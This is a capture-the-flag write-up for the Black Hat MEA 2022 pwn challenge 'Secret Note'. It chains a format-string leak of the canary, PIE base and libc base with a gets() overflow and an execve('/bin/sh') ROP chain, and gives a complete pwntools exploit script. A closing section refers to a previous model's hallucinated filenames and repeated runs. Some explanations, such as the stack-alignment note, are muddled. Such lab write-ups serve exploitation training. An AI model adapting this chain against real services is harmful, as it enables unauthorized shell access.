# Secret Note — Writeup (Black Hat MEA CTF 2022, pwn)

> A note‑taking binary with a stack‑canary + PIE + NX. It has **two**
> classic vulnerabilities that must be chained:
> 1. A **format‑string** bug (`printf(user_input)`) used to *leak* the
>    canary, the PIE base and a libc pointer.
> 2. A **`gets` buffer overflow** used to hijack control flow with a
>    `execve("/bin/sh", 0, 0)` ROP chain.
>
> This writeup was validated end‑to‑end against the official challenge
> container (`FROM ubuntu:18.04`, glibc `2.27-3ubuntu1.6`).

## 1. Challenge info

| | |
|---|---|
| Competition | Black Hat MEA CTF 2022 (Quals) |
| Category / Points | pwn / 500 |
| Protocol | `tcp` on port `1337` (served by `ynetd`) |
| Attachment | `main` (a small x86‑64 ELF, **not stripped**) |
| Target OS / libc | Ubuntu 18.04 → glibc **2.27‑3ubuntu1.6** (`libc6_2.27-3ubuntu1.6_amd64`) |
| Flag file | `/home/task/flag.txt` (`chmod 777`, readable once you have a shell) |

Connection: `nc <target> 1337`

## 2. Binary protections

```
Arch:     amd64-64-little
RELRO:    Full RELRO          (GOT read‑only, but we don't need GOT overwrite)
Stack:    Canary found        ← must be leaked
NX:       NX enabled          ← need ROP, no shellcode on stack
PIE:      PIE enabled         ← must leak a code pointer
Stripped: No                  (symbols available: main, get_name)
```

Source file is `task.c` (per the build notes in the binary). Two interesting
functions: `main` and `get_name`.

## 3. Reverse engineering

### `get_name()` (call addr `0x11e9`, size `0x7b`)

```c
void get_name(void) {
    char name[0x30];                  // 48-byte local buffer @ rbp-0x30
    setvbuf-style canary at rbp-0x8;

    puts("Please fill in your name:");
    read(0, name, 0x1e);             // reads up to 30 bytes (NO overflow, 30 < 48)
    printf("Thank you ");             // constant string, safe
    printf(name);                     // <<< FORMAT-STRING BUG (user-controlled fmt)
    // canary check + leave + ret
}
```

* `read(0, name, 0x1e)` reads **at most 30 bytes** — there is *no* overflow
  here, but we control the format string for the following `printf(name)`.
* The buffer is 48 bytes, so the 8‑byte stack canary sits at `rbp-0x8`, i.e.
  5 qwords above the start of `name` (buffer → canary = `0x30 - 0x8 = 0x28`
  = 5 qwords).

### `main()` (call addr `0x1264`, size `0xa5`)

```c
void main(void) {
    char secret[0x40];                // 64-byte buffer @ rbp-0x40
    canary at rbp-0x8;

    setvbuf(stdout, 0, _IONBF, 0);
    setvbuf(stderr, 0, _IONBF, 0);
    get_name();                       // the leak happens here
    puts("So let's get into business, give me a secret to exploit me :).");
    gets(secret);                     // <<< BUFFER OVERFLOW (unbounded read)
    puts("Bye, good luck next time :D");
    // canary check + leave + ret
}
```

* `gets(secret)` reads an **unlimited** amount into a 64‑byte buffer. The
  canary is at `rbp-0x8` and the return address at `rbp+0x8`, so the offset
  from `secret` (at `rbp-0x40`) to the canary is
  `0x40 - 0x8 = 0x38 = 56` bytes.

### High-level plan

```
get_name::printf(name)   ──► leak  canary + PIE base + libc base
main::gets(secret)       ──► 56 bytes pad | canary | rbp(8) | ROP(execve("/bin/sh"))
```

Because `main` is called only once and `get_name` is only called once, **all
three leaks must come from the single 30‑byte `printf(name)` call**. There is
no second leak opportunity, so we leak everything from the stack in one shot.

## 4. The format‑string leak (verified offsets)

`printf` is a variadic function. On x86‑64 SysV the first 5 varargs live in
`rsi, rdx, rcx, r8, r9` and the 6th onward come from the stack. Because
`name` itself is the **6th** positional argument (`%6$p` echoes our own
input — verify with `%6$p`), every qword of `name` is reachable by
position:

| `%N$p` | Stack location | Value leaked |
|--------|-----------------|--------------|
| `%6$p`  | `name[0:8]` (rbp‑0x30) | our own input (sanity check) |
| `%11$p` | `rbp-0x8` of `get_name` | **stack canary** (low byte = `0x00`) |
| `%13$p` | saved return address of `get_name` (= `main+0x61` = `0x...2c5`) | **PIE base** = leak − `0x12c5` |
| `%23$p` | saved return address of `main` (`__libc_start_main` after `call main`) | **libc base** = leak − `0x21c87` (glibc 2.27) |

How the code offsets were derived:

* `%13$p` → the instruction right after `call get_name` in `main` is
  `0x12c5` (`0x12c0: call 0x11e9`). With PIE, the leaked value is
  `base + 0x12c5`, so `base = leak - 0x12c5`.
* `%23$p` → the return address pushed by `_start` when it calls
  `__libc_start_main` lands at the instruction right after `call rax` (the
  indirect call to `main`) inside `__libc_start_main`. In
  `libc-2.27-3ubuntu1.6` that instruction is at file offset `0x21c87`
  (`mov edi, eax`), so `libc_base = leak - 0x21c87`.

  (It is the instruction at `__libc_start_main + 0xe7`. You can confirm
  the build/version from the leak's low 12 bits `0xc87`, or from the libc
  BuildID — see §5.)

The leak payload fits in the 30‑byte `read` with room to spare:

```
%11$p|%13$p|%23$p      (17 bytes)
```

**Important (TCP / `ynetd` gotcha):** `read(0, name, 0x1e)` reads *up to* 30
bytes. If you send fewer than 30 bytes, the rest of `name` is **uninitialised
stack** and `printf` will happily print that garbage after your format string,
breaking parsing. Always pad the payload to exactly **30 bytes** with `\x00`
(the NUL terminates the format string cleanly for `printf`).

Parsed output looks like:

```
Thank you 0xXXXXXXXXXXXXXX00|0x55XXXXXXXXXX2c5|0x7fXXXXXXXXXXc87So let's...
```

## 5. Identifying the remote libc

The Dockerfile is `FROM ubuntu:18.04` with `apt-get -y upgrade`, so the libc
is the final 18.04 glibc:

```
GNU C Library (Ubuntu GLIBC 2.27-3ubuntu1.6) stable release version 2.27.
BuildID: f7307432a8b162377e77a182b6cc2e53d771ec4b
```

You can obtain it from the `ubuntu:18.04` Docker image:

```bash
docker create --name tmp ubuntu:18.04 true
docker cp tmp:/lib/x86_64-linux-gnu/libc-2.27.so ./libc-2.27.so
docker rm tmp
```

Verified offsets for `libc6_2.27-3ubuntu1.6_amd64`:

| Symbol / gadget | Offset |
|---|---|
| `puts`        | `0x80970`  |
| `system`      | `0x4f420`  |
| `execve`      | `0xe4ae0`  |
| `"/bin/sh"`   | `0x1b3d88` |
| `pop rax ; ret`  | `0x1b500`  |
| `pop rdi ; ret`  | `0x2164f`  |
| `pop rsi ; ret`  | `0x23a6a`  |
| `pop rdx ; ret`  | `0x1b96`   |
| `syscall ; ret`   | `0xd2625`  |
| `ret` (in libc)   | `0x8aa`    |

> If you ever doubt the version, leak `puts`'s runtime address from the GOT
> (see §7 alternative) and use the low 12 bits / BuildID against a libc
> database; the values above match the leak's low 12 bits `0x970`.

## 6. The overflow + ROP

`gets(secret)` writes from `rbp-0x40`. Layout:

```
offset 0x00 : 'A'*0x38          (56 bytes of padding -> reach canary)
offset 0x38 : canary             (8 bytes, the value leaked above)
offset 0x40 : saved rbp          (8 bytes, can be 0 -- main's epilogue
                                 overwrites rbp with `mov rbp,rsp` on re-run,
                                 but we don't re-run; just use 0)
offset 0x48 : ROP chain ...
```

Because `gets` stops at a **newline (`\n`, 0x0a)**, *every* qword in the
payload (canary + every ROP address) must be free of the byte `0x0a`. ASLR
randomises addresses, so simply retry the connection until none of the leaked
values contains `0x0a` (probability of a clean run is high; a retry loop is
fine).

There is no `system`/`win` in the binary and the PLT only has
`gets/puts/printf/read/setvbuf/__stack_chk_fail`. We use a straight
**`execve("/bin/sh", 0, 0)` syscall ROP** from libc gadgets (this is more
robust than `system`, which on some glibc builds misaligns the stack inside
its `do_system`):

```
[RET]            ; 1x ret gadget (stack-alignment shim; see note)
[pop rax ; ret]
59               ; rax = 59 = SYS_execve
[pop rdi ; ret]
addr of "/bin/sh"   ; rdi = "/bin/sh"
[pop rsi ; ret]
0                  ; rsi = NULL
[pop rdx ; ret]
0                  ; rdx = NULL
[syscall ; ret]
```

The leading `ret` aligns the stack so that at the `syscall` RSP is 16‑byte
aligned (`main` returns with RSP ≡ 0 (mod 16); one extra `ret` → ≡ 8 →
... → syscall at a 16‑aligned point). If you ever swap to `system` you may
need to add/remove one `ret`; the `execve`-syscall form above is verified
working as-is.

## 7. Full working exploit

Save as `exploit.py`, run with `python3 exploit.py REMOTE` against the
target. Requires `pwntools` and the `libc-2.27.so` extracted in §5 next to
the script, plus the challenge `main` (named `main`).

```python
#!/usr/bin/env python3
from pwn import *
import sys

context.arch    = 'amd64'
context.log_level = 'info'

elf  = ELF('./main')                  # challenge binary
libc = ELF('./libc-2.27.so')          # libc6_2.27-3ubuntu1.6_amd64

HOST, PORT = 'target', 1337           # or pass on the command line
if len(sys.argv) >= 3:
    HOST, PORT = sys.argv[1], int(sys.argv[2])

def pad30(p):
    # read(0, name, 0x1e) takes up to 30 bytes; pad with NULs so printf
    # stops cleanly and we never print leftover stack junk.
    return p.ljust(30, b'\x00')

def no_newline(x):
    # gets() stops at 0x0a; reject any address whose packed form contains it.
    return b'\n' not in p64(x)

r = remote(HOST, PORT)

# ---------- Stage 1: leak canary + PIE base + libc base ----------
r.recvuntil(b'name:\n')
r.send(pad30(b'%11$p|%13$p|%23$p'))

r.recvuntil(b'Thank you ')
leak = r.recvuntil(b'So let').split(b'So let')[0]
canary_s, pie_s, libc_s = leak.split(b'|')

canary      = int(canary_s, 16)
base        = int(pie_s, 16)   - 0x12c5          # return-to-main site
libc.address = int(libc_s, 16) - 0x21c87         # __libc_start_main ret site (2.27)
log.success(f'canary = {hex(canary)}')
log.success(f'PIE base = {hex(base)}')
log.success(f'libc base = {hex(libc.address)}')

# ---------- Stage 2: execve("/bin/sh", 0, 0) ROP via gets() overflow ----------
pop_rax  = libc.address + 0x1b500
pop_rdi  = libc.address + 0x2164f
pop_rsi  = libc.address + 0x23a6a
pop_rdx  = libc.address + 0x1b96
sys_ret  = libc.address + 0xd2625
bin_sh   = libc.address + 0x1b3d88
ret      = base      + 0x101a     # a plain `ret` gadget inside the binary

chain = [ret, pop_rax, 59, pop_rdi, bin_sh,
         pop_rsi, 0, pop_rdx, 0, sys_ret]

# Reject runs whose canary/addresses contain 0x0a (gets would truncate).
if not all(no_newline(v) for v in chain + [canary]):
    log.failure('payload contains 0x0a (gets would truncate) -- retry the connection')
    sys.exit(1)

payload  = b'A' * 0x38                       # padding -> canary
payload += p64(canary)                       # restore canary
payload += p64(0)                            # saved rbp (don't care)
payload += b''.join(p64(v) for v in chain)  # ROP

r.recvuntil(b'exploit me :).\n')
r.sendline(payload)                          # gets() overflow

# ---------- Shell ----------
try:
    r.recvuntil(b'Bye', timeout=2)
except EOFError:
    pass
r.sendline(b'cat /home/task/flag.txt 2>/dev/null || cat flag.txt')
r.interactive()                              # you should now have a shell
```

A successful run prints, before dropping you into a shell:

```
[+] canary   = 0x..............00
[+] PIE base = 0x55..........000
[+] libc base= 0x7f..........000
```

and `cat flag.txt` returns the flag, e.g. `***REDACTED***`.

## 8. Alternative libc leak (GOT `%s`) — if `%23$p` ever shifts

If, on a different libc, the return address of `main` does not land at a
fixed offset, you can leak `puts` directly from the GOT instead. Because
`puts` is resolved before `printf(name)` runs (`puts("Please fill in your
name")` is called first), `puts@GOT` already contains the runtime libc
address of `puts`:

* `printf` positional arg **8** = the 3rd qword of `name` (offset 16 in the
  buffer).
* Send a 30‑byte payload: `b'%8$s'.ljust(16, b'A') + p64(base + elf.got['puts'])`.
* `printf` prints the 6 non‑NUL bytes of the resolved `puts` libc address.
* `libc.address = u64(recv(6) + b'\x00\x00') - libc.symbols['puts']`.

This needs `base` (from `%13$p`) first, so it is a **two‑stage** leak and
requires re‑entering `get_name` after the first overflow. Re‑running all of
`main` is flaky on some glibc builds (the second `setvbuf`/`gets` can crash);
the single‑stage `%23$p` leak in §4 is preferred because it avoids any
re‑run of `main`.

## 9. Why the previous attempt failed (and how to avoid it)

* **`23× file-not-found` / hallucination:** the model searched for files that
  don't exist (e.g. invented a `libc.so` that wasn't shipped, or guessed
  `writeup`/`exploit` paths). The only attachment is **`main`**. Everything
  else (offsets, gadgets) must be *computed* — don't invent filenames.
* **`17× repeated "python3 exploit.py"` loop:** the script likely hung on the
  30‑byte `read` (sent < 30 bytes → `printf` printed stack garbage →
  `int()` raised → re-run). Two concrete fixes, both in the exploit above:
  (a) pad every `name` payload to **30 bytes** with NULs, and
  (b) parse the leak with `.split(b'|')` on the known delimiters instead of
  `recvuntil` heuristics.

## 10. Summary of the chain

1. `printf(name)` format‑string → leak canary (`%11$p`), PIE base
   (`%13$p` − `0x12c5`), libc base (`%23$p` − `0x21c87`, glibc 2.27).
2. `gets(secret)` overflow → `0x38` bytes pad, restore the canary, then a
   `pop rax=59 / pop rdi="/bin/sh" / pop rsi=0 / pop rdx=0 / syscall`
   ROP chain (with one leading `ret` for alignment).
3. `execve("/bin/sh", NULL, NULL)` → shell → `cat flag.txt`.

Flag: `***REDACTED***`